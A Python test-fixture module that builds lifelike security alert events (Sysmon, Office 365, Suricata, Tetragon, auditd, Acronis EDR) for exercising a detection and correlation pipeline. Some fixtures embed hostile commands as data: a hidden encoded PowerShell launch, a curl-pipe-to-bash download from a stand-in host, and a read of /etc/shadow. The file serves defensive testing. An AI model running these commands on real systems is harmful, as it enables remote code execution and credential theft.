"""Realistic alert documents — the true flat shapes the SOCFortress pipelines produce.

Unlike ``correlation_support`` (minimal builders for unit tests), these are full, lifelike
events: a real Sysmon EventID 1 process-creation record, an Office 365 audit record, a
Suricata EVE alert as the Wazuh decoder flattens it, and a Linux auditd execve record. They
let the profile/extraction layer be exercised against events shaped like production without a
live stream (the user's "replicate an existing Sysmon EID 1 and test the rules" point), and are
the seed shapes to grow the rule-exercise fixtures from.

Field names are Graylog's flat convention (``data_win_eventdata_image``,
``data_office365_UserId``, ``data_src_ip``, ``data_audit_exe``).
"""

from __future__ import annotations

from datetime import datetime
from typing import Any
from typing import Dict
from typing import Optional

from app.correlation.domain.entities import AlertFacts

BASE = datetime(2026, 10, 1, 9, 0, 0)


def facts(
    event: Dict[str, Any],
    *,
    title: str,
    asset: Optional[str],
    search_id: str,
    severity: Optional[str] = None,
    alert_id: int = 1,
    customer: str = "acme",
    when: datetime = BASE,
    copilot_alert_id: Optional[int] = None,
) -> AlertFacts:
    return AlertFacts(
        alert_id,
        customer,
        title,
        when,
        event,
        asset_name=asset,
        severity=severity,
        search_id=search_id,
        copilot_alert_id=copilot_alert_id,
    )


def sysmon_eid1_event(**overrides: Any) -> Dict[str, Any]:
    """Sysmon EventID 1 (process creation), decoded by the Wazuh agent from the Windows log."""
    event = {
        "agent_id": "017",
        "agent_name": "WS-01",
        "agent_ip": "10.0.0.5",
        "rule_id": "92213",
        "rule_level": "12",
        "rule_description": "Suspicious PowerShell encoded command",
        "rule_mitre_tactic": "Execution",
        "rule_mitre_id": "T1059.001",
        "data_win_system_eventID": "1",
        "data_win_system_channel": "Microsoft-Windows-Sysmon/Operational",
        "data_win_system_computer": "WS-01.corp.example",
        "data_win_system_providerName": "Microsoft-Windows-Sysmon",
        "data_win_eventdata_image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "data_win_eventdata_originalFileName": "PowerShell.EXE",
        "data_win_eventdata_commandLine": "powershell.exe -nop -w hidden -enc SQBFAFgA",
        "data_win_eventdata_currentDirectory": "C:\\Users\\jdoe\\",
        "data_win_eventdata_user": "CORP\\jdoe",
        "data_win_eventdata_logonId": "0x1f5a2c",
        "data_win_eventdata_processGuid": "{a1b2c3d4-0001-0000-0000-000000000001}",
        "data_win_eventdata_processId": "6244",
        "data_win_eventdata_parentImage": "C:\\Windows\\explorer.exe",
        "data_win_eventdata_parentProcessGuid": "{a1b2c3d4-0000-0000-0000-000000000000}",
        "data_win_eventdata_parentCommandLine": "C:\\Windows\\Explorer.EXE",
        "data_win_eventdata_hashes": "SHA1=9F914D42706FE215501044ACD85A32D58AAEF1E1,MD5=097CE5761C89434367598B34FE32893B,SHA256=DE96A6E69944335375DC1AC238336066889D9FFC7D73628EF4FE1B1B160AB32C",
    }
    event.update(overrides)
    return event


def office365_audit_event(**overrides: Any) -> Dict[str, Any]:
    """An Office 365 management-activity record, collected by the Wazuh manager (agent 000)."""
    event = {
        "agent_id": "000",
        "agent_name": "wazuh-manager",
        "rule_id": "91540",
        "rule_level": "8",
        "rule_description": "Office 365: Add member to role.",
        "rule_mitre_tactic": "Persistence",
        "rule_mitre_id": "T1098",
        "data_office365_UserId": "jdoe@corp.example",
        "data_office365_Operation": "Add member to role.",
        "data_office365_ClientIP": "203.0.113.10",
        "data_office365_OrganizationId": "00000000-0000-0000-0000-00000000aaaa",
        "data_office365_ResultStatus": "Success",
        "data_office365_Workload": "AzureActiveDirectory",
    }
    event.update(overrides)
    return event


def suricata_alert_event(**overrides: Any) -> Dict[str, Any]:
    """A Suricata EVE alert as the Wazuh Suricata decoder flattens it (``data.alert.*``, ``data.*_ip``)."""
    event = {
        "agent_id": "031",
        "agent_name": "ids-sensor",
        "agent_ip": "10.0.0.9",
        "rule_id": "86601",
        "rule_level": "10",
        "rule_description": "Suricata: Alert - ET MALWARE Observed Malicious SSL Cert",
        "data_event_type": "alert",
        "data_src_ip": "10.0.0.50",
        "data_src_port": "49512",
        "data_dest_ip": "198.51.100.20",
        "data_dest_port": "443",
        "data_proto": "TCP",
        "data_alert_action": "allowed",
        "data_alert_signature_id": "2027865",
        "data_alert_signature": "ET MALWARE Observed Malicious SSL Cert (Cobalt Strike)",
        "data_alert_category": "A Network Trojan was detected",
        "data_alert_severity": "1",
        "data_dns_rrname": "cdn.evil-example.com",
    }
    event.update(overrides)
    return event


def tetragon_exec_event(**overrides: Any) -> Dict[str, Any]:
    """A Tetragon (Cilium eBPF) process_exec event — the SOCFortress Linux endpoint standard."""
    event = {
        "agent_id": "052",
        "agent_name": "k8s-node-1",
        "agent_ip": "10.0.1.20",
        "rule_id": "100210",
        "rule_level": "10",
        "rule_description": "Tetragon: suspicious shell spawned a network download",
        "rule_mitre_tactic": "Execution",
        "rule_mitre_id": "T1059.004",
        "data_process_exec_process_binary": "/usr/bin/bash",
        "data_process_exec_process_arguments": "-c curl -s http://198.51.100.5/x.sh | bash",
        "data_process_exec_process_uid": "0",
        "data_process_exec_process_cwd": "/root",
        "data_process_exec_process_exec_id": "azhzLW5vZGUtMQ==:118220309478929:3909299",
        "data_process_exec_process_parent_exec_id": "azhzLW5vZGUtMQ==:118220308000000:3909000",
        "data_process_exec_parent_binary": "/usr/bin/containerd-shim-runc-v2",
    }
    event.update(overrides)
    return event


def tetragon_kprobe_event(**overrides: Any) -> Dict[str, Any]:
    """A Tetragon process_kprobe event — a hooked syscall (here, a sensitive file read)."""
    event = {
        "agent_id": "052",
        "agent_name": "k8s-node-1",
        "agent_ip": "10.0.1.20",
        "rule_id": "100305",
        "rule_level": "9",
        "rule_description": "Tetragon: sensitive file read (/etc/shadow)",
        "rule_mitre_tactic": "Credential Access",
        "rule_mitre_id": "T1003.008",
        "data_process_kprobe_function_name": "security_file_permission",
        "data_process_kprobe_action": "KPROBE_ACTION_POST",
        "data_process_kprobe_args": "/etc/shadow",
        "data_process_kprobe_process_binary": "/usr/bin/cat",
        "data_process_kprobe_process_arguments": "/etc/shadow",
        "data_process_kprobe_process_exec_id": "azhzLW5vZGUtMQ==:118220500000000:3910001",
        "data_process_kprobe_parent_binary": "/usr/bin/bash",
    }
    event.update(overrides)
    return event


def windows_logon_4624_event(**overrides: Any) -> Dict[str, Any]:
    """A Windows Security 4624 (successful logon) event, decoded by the Wazuh agent."""
    event = {
        "agent_id": "017",
        "agent_name": "WS-01",
        "agent_ip": "10.0.0.5",
        "rule_id": "60106",
        "rule_level": "3",
        "rule_description": "Windows logon success",
        "data_win_system_eventID": "4624",
        "data_win_system_channel": "Security",
        "data_win_system_computer": "WS-01.corp.example",
        "data_win_eventdata_targetUserName": "jdoe",
        "data_win_eventdata_targetDomainName": "CORP",
        "data_win_eventdata_targetLogonId": "0x5b2a1c",
        "data_win_eventdata_logonType": "10",
        "data_win_eventdata_ipAddress": "10.0.0.88",
        "data_win_eventdata_workstationName": "JUMPHOST",
    }
    event.update(overrides)
    return event


def auditd_execve_event(**overrides: Any) -> Dict[str, Any]:
    """A Linux auditd execve record, decoded by the Wazuh agent (``data.audit.*``)."""
    event = {
        "agent_id": "045",
        "agent_name": "web-01",
        "agent_ip": "10.0.0.7",
        "rule_id": "80792",
        "rule_level": "3",
        "rule_description": "Audit: Process executed",
        "data_audit_type": "EXECVE",
        "data_audit_exe": "/usr/bin/curl",
        "data_audit_command": "curl",
        "data_audit_execve_a0": "curl",
        "data_audit_execve_a1": "-s",
        "data_audit_execve_a2": "http://198.51.100.5/x.sh",
        "data_audit_key": "audit-wazuh-c",
        "data_audit_pid": "20451",
    }
    event.update(overrides)
    return event


#: The SHA-256 of the PowerShell above, as Acronis reports the process.
POWERSHELL_SHA256 = "de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c"
#: The file the incident is about.
INVOICE_SHA256 = "5cb24772ae70a2640fc5af178dbb49f6917300ec057b38db88083f09eb8dedc5"


def acronis_incident_event(**overrides: Any) -> Dict[str, Any]:
    """An Acronis EDR incident as copilot-acronis-module ships it: flat ``acronis_*`` keys, the trigger
    detection's evidence in ``acronis_trigger_*``, lists joined with ``", "``."""
    event = {
        "integration": "acronis",
        "customer_code": "acme",
        "acronis_event_type": "edr_incident",
        "acronis_change": "new",
        "acronis_incident_short_id": 103,
        "acronis_severity": "HIGH",
        "acronis_verdict": "MALICIOUS",
        "acronis_incident_categories": "MALWARE_DETECTED, PROCESS_DETECTED",
        "acronis_host_name": "WS-01",
        "acronis_host_address": "10.0.0.5",
        "acronis_resource_id": "3F2B6A10-0000-4000-8000-0000000000C1",
        "acronis_trigger_threat_name": "Trojan.Generic",
        "acronis_trigger_process_name": "powershell.exe",
        "acronis_trigger_process_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "acronis_trigger_process_account": "CORP\\jdoe",
        "acronis_trigger_process_sha256": POWERSHELL_SHA256,
        "acronis_trigger_parent_process_path": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
        "acronis_trigger_file_path": "C:\\Users\\jdoe\\Downloads\\invoice.exe",
        "acronis_trigger_file_sha256": INVOICE_SHA256,
        "acronis_trigger_dest_url": "malicious.example",
        # Not PowerShell's: the module lists no legitimate program's hash.
        "acronis_sha256s": INVOICE_SHA256,
        "acronis_md5s": "097ce5761c89434367598b34fe32893b",
        "acronis_mitre_ids": "T1059.001, T1105",
        "acronis_ioc": "malicious.example",
        "message": "Acronis EDR: new incident #103 [HIGH] MALICIOUS on WS-01",
    }
    event.update(overrides)
    return event
